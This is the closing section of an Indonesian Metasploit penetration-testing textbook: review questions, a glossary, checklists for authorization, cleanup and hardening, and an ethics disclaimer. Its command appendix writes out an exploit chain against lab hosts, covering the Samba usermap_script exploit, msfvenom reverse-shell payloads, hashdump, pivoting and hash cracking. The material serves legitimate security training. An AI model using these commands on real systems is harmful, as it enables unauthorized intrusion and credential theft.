**K.5 Review Bagian V — Pertahanan dan Pelaporan**  
**Poin kunci:** matriks serangan-pertahanan, lima prinsip pertahanan, EDR/SIEM,  
struktur laporan, & pembersihan.  
**Lima prinsip pertahanan utama?**  
Kurangi permukaan serang, patch cepat, segmentasi, least privilege, pemantauan.  
**K.6 Review Bagian VI — Layanan Tambahan**  
**Poin kunci:** Telnet, r-services, ingreslock, MySQL/PostgreSQL, VNC, NFS, SMTP, X11;  
penyebab umum kompromi.  
**Tiga penyebab umum kompromi lintas-layanan?**  
Kredensial lemah/default, protokol plaintext, konfigurasi permisif.  
**K.7 Review Bagian VII — Kerentanan Bersejarah**  
**Poin kunci:** Heartbleed (over-read), Log4Shell (JNDI), Dirty COW (race condition),  
PrintNightmare (driver), Spring4Shell (binding).  
**Mengapa Log4Shell begitu berdampak?**  
Log4j tersebar luas; input yang dicatat memicu JNDI lookup ke server penyerang.  
**K.8 Review Bagian VIII — Perkakas**  
**Poin kunci:** Burp, sqlmap, Wireshark, Hydra, Responder, BloodHound,  
Nikto/Gobuster; kapan memakai masing-masing.  
**Kapan beralih dari Metasploit ke Burp?**  
Untuk analisis & manipulasi halus lapisan aplikasi web.  
**K.9 Review Bagian IX — Wawasan Luas**  
**Poin kunci:** nirkabel, rekayasa sosial, mobile, kriptografi, respons insiden, threat  
hunting, tren cloud.  
**Mengapa Base64 bukan enkripsi?**  
Hanya encoding tanpa kunci; dapat didekode siapa saja.  
**Lampiran L: Glosarium Diperluas (per Huruf)**  
**L.1 A–B**  
**Access Control**  
Mekanisme yang menentukan siapa boleh mengakses sumber daya apa.  
**Agent**  
Program kecil pada host yang menjalankan tugas atas nama sistem pusat.  
**Beacon**  
Sinyal berkala dari implan ke server kendali (C2).  
**Blue Team**  
Tim yang bertugas mempertahankan sistem.  
**L.2 C–D**  
**C2 (Command & Control)**  
Infrastruktur yang mengendalikan sistem terkompromi.  
**Credential Stuffing**  
Memakai kredensial bocor dari satu layanan pada layanan lain.  
**DFIR**  
Digital Forensics and Incident Response.  
**DMZ**  
Zona jaringan perantara antara internet dan internal.  
**L.3 E–F**  
**Egress Filtering**  
Penyaringan lalu lintas keluar untuk membatasi C2/exfiltrasi.  
**Exfiltration**  
Pemindahan data curian keluar dari jaringan korban.  
**Fingerprinting**  
Mengidentifikasi versi/jenis sistem dari karakteristiknya.  
**Fuzzing**  
Mengirim input acak/malformed untuk menemukan bug.  
**L.4 G–I**  
**Hardening**  
Memperkuat sistem dengan mengurangi permukaan serang.  
**IoC**  
Indicator of Compromise; artefak yang menandakan pelanggaran.  
**Implant**  
Kode persisten yang ditanam penyerang pada target.  
**Integrity Check**  
Verifikasi bahwa data/berkas tidak diubah.  
**L.5 J–L**  
**JNDI**  
Java Naming and Directory Interface; disalahgunakan pada Log4Shell.  
**Keylogger**  
Perekam ketukan tombol.  
**Lateral Movement**  
Berpindah antar-sistem dalam jaringan.  
**Least Privilege**  
Memberi hak seminimal yang diperlukan.  
**L.6 M–O**  
**MFA**  
Multi-Factor Authentication.  
**Null Session**  
Koneksi SMB tanpa kredensial yang dapat membocorkan info.  
**Obfuscation**  
Menyamarkan kode/payload agar sulit dianalisis.  
**OSINT**  
Open-Source Intelligence.  
**L.7 P–R**  
**Persistence**  
Mempertahankan akses setelah reboot.  
**Privilege Escalation**  
Menaikkan hak akses.  
**Red Team**  
Tim yang mensimulasikan serangan menyeluruh.  
**Rootkit**  
Malware yang menyembunyikan keberadaannya dengan hak tinggi.  
**L.8 S–T**  
**Sandbox**  
Lingkungan terisolasi untuk menjalankan kode tak tepercaya.  
**SIEM**  
Security Information and Event Management.  
**SOC**  
Security Operations Center.  
**Threat Hunting**  
Pencarian proaktif atas ancaman tersembunyi.  
**L.9 U–Z**  
**Vishing**  
Rekayasa sosial via telepon.  
**WAF**  
Web Application Firewall.  
**Watering Hole**  
Menyusupi situs yang sering dikunjungi target.  
**Zero Day**  
Kerentanan yang belum memiliki tambalan/belum diketahui vendor.  
**Zero Trust**  
Model keamanan tanpa kepercayaan default.  
**Lampiran M: Katalog Skenario Perintah Cepat**  
**M.1 Memulai Sesi Kerja**  
sudo systemctl start postgresql msfconsole msf6 > db_status msf6 > workspace -a proyek_baru  
**M.2 Pemetaan Awal**  
msf6 > db_nmap -sn 192.168.56.0/24 msf6 > db_nmap -sV -p- 192.168.56.101 msf6 > hosts msf6 > services  
**M.3 Mencari dan Memilih Modul**  
msf6 > search type:exploit name:samba msf6 > use exploit/multi/samba/usermap_script msf6 > info msf6 > show options  
**M.4 Menyiapkan dan Menjalankan Exploit**  
msf6 > set RHOSTS 192.168.56.101 msf6 > set payload cmd/unix/reverse msf6 > set LHOST 192.168.56.1 msf6 > check msf6 > exploit  
**M.5 Mengelola Sesi**  
msf6 > sessions -l msf6 > sessions -i 1 meterpreter > background msf6 > sessions -K  
**M.6 Membuat Payload (Lab)**  
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f elf -o uji.elf msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o uji.exe  
msfvenom --list formats  
**M.7 Menjalankan Handler**  
msf6 > use exploit/multi/handler msf6 > set payload linux/x64/meterpreter/reverse_tcp msf6 > set LHOST 192.168.56.1 msf6 > set LPORT 4444 msf6 > run  
**M.8 Pasca-Eksploitasi Cepat**  
meterpreter > sysinfo meterpreter > getuid meterpreter > run post/multi/recon/local_exploit_suggester meterpreter > hashdump  
**M.9 Pivoting**  
meterpreter > run autoroute -s 10.10.10.0/24 msf6 > use auxiliary/scanner/portscan/tcp msf6 > set RHOSTS 10.10.10.5 msf6 > run  
**M.10 Cracking Hash**  
john --format=nt hashes.txt --wordlist=rockyou.txt hashcat -m 1000 hashes.txt rockyou.txt john --show hashes.txt  
**M.11 Ekspor untuk Pelaporan**  
msf6 > db_export -f xml laporan.xml msf6 > loot msf6 > creds msf6 > vulns  
**M.12 Mengakhiri dan Membersihkan**  
msf6 > sessions -K msf6 > jobs -K  
**Kembalikan VM lab ke snapshot bersih**  
**Lampiran N: Daftar Periksa (Checklist) Pengujian**  
Daftar periksa praktis untuk setiap tahap. Gunakan sebagai pengingat agar tidak ada  
langkah penting yang terlewat.  
**N.1 Checklist Pra-Engagement**  
Izin tertulis (RoE) ditandatangani.  
- Ruang lingkup (IP/domain) disepakati dan terdokumentasi.  
- Jendela waktu pengujian ditetapkan.  
- Metode yang diizinkan (DoS? social engineering?) diklarifikasi.  
- Kontak darurat tersedia.  
- Klausul kerahasiaan (NDA) disepakati.  
**N.2 Checklist Setup Lab**  
Hypervisor terpasang; virtualisasi aktif di BIOS.  
- Kali dan mesin target terpasang.  
- Jaringan Host-Only/Internal (bukan Bridged).  
- Snapshot "clean" dibuat untuk setiap target.  
Konektivitas antar-VM diverifikasi.  
- Database Metasploit aktif.  
**N.3 Checklist Reconnaissance**  
Host hidup diidentifikasi.  
OSINT pasif dilakukan (bila dalam lingkup).  
Workspace database dibuat.  
Catatan awal didokumentasikan.  
**N.4 Checklist Scanning**  
Pemindaian penuh port (-p-) dijalankan.  
Deteksi versi (-sV) dan OS (-O).  
Skrip NSE kerentanan dijalankan.  
Hasil tersimpan ke database.  
Setiap layanan + versi dicatat.  
**N.5 Checklist Analisis Kerentanan**  
Versi dicocokkan dengan CVE/searchsploit.  
Hasil pemindai (Nessus/OpenVAS) diimpor bila ada.  
Temuan diprioritaskan berdasarkan CVSS & dampak.  
False positive divalidasi dengan check .  
**N.6 Checklist Eksploitasi**  
Modul yang tepat dipilih (peringkat tinggi diutamakan).  
Parameter wajib (RHOSTS, LHOST) diatur.  
Payload sesuai platform dipilih.  
check dijalankan bila tersedia.  
Eksploitasi didokumentasikan (waktu, hasil).  
**N.7 Checklist Post-Exploitation**  
Identitas & hak diverifikasi (getuid).  
Informasi sistem dikumpulkan.  
Eskalasi hak dicoba bila perlu (dalam lingkup).  
Bukti dampak ditangkap (screenshot, hash).  
Semua artefak yang ditanam dicatat untuk pembersihan.  
**N.8 Checklist Pelaporan**  
Executive summary disusun.  
Setiap temuan: keparahan, bukti, dampak, rekomendasi.  
Rekomendasi diprioritaskan.  
Data mentah dilampirkan.  
Laporan hanya diserahkan ke pihak berwenang.  
**N.9 Checklist Pembersihan**  
Semua sesi diakhiri.  
Payload, akun, tugas terjadwal dihapus.  
Perubahan konfigurasi dikembalikan.  
Lab dikembalikan ke snapshot bersih.  
**N.10 Checklist Hardening (Bertahan)**  
Patch terbaru diterapkan.  
Layanan tak terpakai dinonaktifkan.  
Kredensial default diganti; kata sandi kuat.  
Least privilege diterapkan.  
Protokol plaintext (Telnet/FTP) dihapus.  
Pemantauan & logging aktif.  
**N.11 Checklist Keamanan Active Directory**  
LLMNR/NBT-NS dinonaktifkan.  
SMB signing diaktifkan.  
LAPS diterapkan untuk admin lokal.  
Tiered administration diberlakukan.  
Kata sandi akun layanan kuat (anti-Kerberoasting).  
Print Spooler dimatikan pada DC.  
**N.12 Checklist Keamanan Aplikasi Web**  
Parameterized query (anti-SQLi).  
Output encoding & CSP (anti-XSS).  
Validasi input menyeluruh.  
Kontrol akses diuji (anti-IDOR).  
Komponen pihak ketiga diperbarui.  
WAF & logging aktif.  
**Penutup dan Jalur Belajar**  
**Ringkasan Perjalanan**  
Buku ini membawa pembaca dari fondasi jaringan dan sistem, melalui arsitektur Metasploit dan pembangunan laboratorium, ke praktik eksploitasi nyata terhadap puluhan kerentanan terdokumentasi, lalu ke kombinasi alat, teknik lanjutan, domain keamanan yang lebih luas, dan akhirnya ke pertahanan serta pelaporan. Benang merahnya konsisten: **memahami serangan untuk membangun pertahanan** , dan selalu di dalam pagar laboratorium yang legal.  
Satu pelajaran muncul berulang kali di hampir setiap bab: mayoritas eksploitasi menyasar kerentanan yang **sudah memiliki tambalan atau mitigasi yang diketahui** . Pembela yang disiplin — yang menambal cepat, mengkonfigurasi dengan aman, menerapkan least privilege, dan memantau — menetralkan sebagian besar serangan. Metasploit, pada akhirnya, adalah guru pertahanan terbaik: ia menunjukkan dengan tepat apa yang harus kita lindungi.  
**Lima Kebenaran yang Berulang**  
1. Kredensial lemah/default, protokol plaintext, dan konfigurasi permisif adalah  
penyebab mayoritas kompromi — bukan bug eksotis.  
1. Input tak tepercaya yang mencapai interpreter/shell/lookup adalah pola  
kerentanan yang terus berulang.  
1. Prinsip least privilege membatasi dampak setiap pelanggaran.  
2. Manajemen patch yang cepat adalah pertahanan tunggal paling efektif.  
**Jalur Belajar yang Disarankan**  
1. Kuasai Linux dan jaringan dasar hingga mahir.  
2. Bangun laboratorium dan tuntaskan seluruh Metasploitable 2 (Lampiran H).  
3. Lanjut ke Metasploitable 3 dan skenario Active Directory.  
4. Latih di TryHackMe (jalur Jr Penetration Tester), lalu Hack The Box.  
5. Pelajari keamanan web mendalam via DVWA, Juice Shop, dan PortSwigger  
Academy.  
1. Kejar sertifikasi legal dan diakui: eJPT → PNPT → OSCP.  
2. Dalami sisi bertahan: deteksi, DFIR, dan threat hunting.  
3. Terus ikuti perkembangan: CVE baru, teknik baru, yang tetap berlaku.  
**Kata Akhir**  
Keamanan siber adalah perjalanan tanpa garis akhir. Alat berubah, kerentanan baru muncul, teknologi bergeser — tetapi prinsip dasarnya tetap: lindungi kerahasiaan,  
integritas, dan ketersediaan; berpikir seperti penyerang untuk bertahan seperti penjaga; dan tidak pernah melampaui batas izin dan etika. Semoga buku ini menjadi  
fondasi yang kokoh bagi perjalanan Anda.  
**Penegasan akhir.** Dokumen ini disusun untuk pembelajaran keamanan siber yang bertanggung jawab. Mempraktikkan teknik di sini terhadap sistem tanpa izin adalah ilegal dan melanggar profesi. Gunakan pengetahuan ini untuk melindungi dan memperkuat, bukan untuk merusak. Jadilah penjaga, bukan perusak.  

## Catatan lisensi & sumber

Materi adalah tulisan ulang orisinal berdasarkan buku sumber dan dokumentasi
resmi Metasploit (BSD/open-source milik Rapid7). Nama modul, perintah, dan CVE
bersifat faktual. Lihat `LICENSE` dan `README.md` §7.
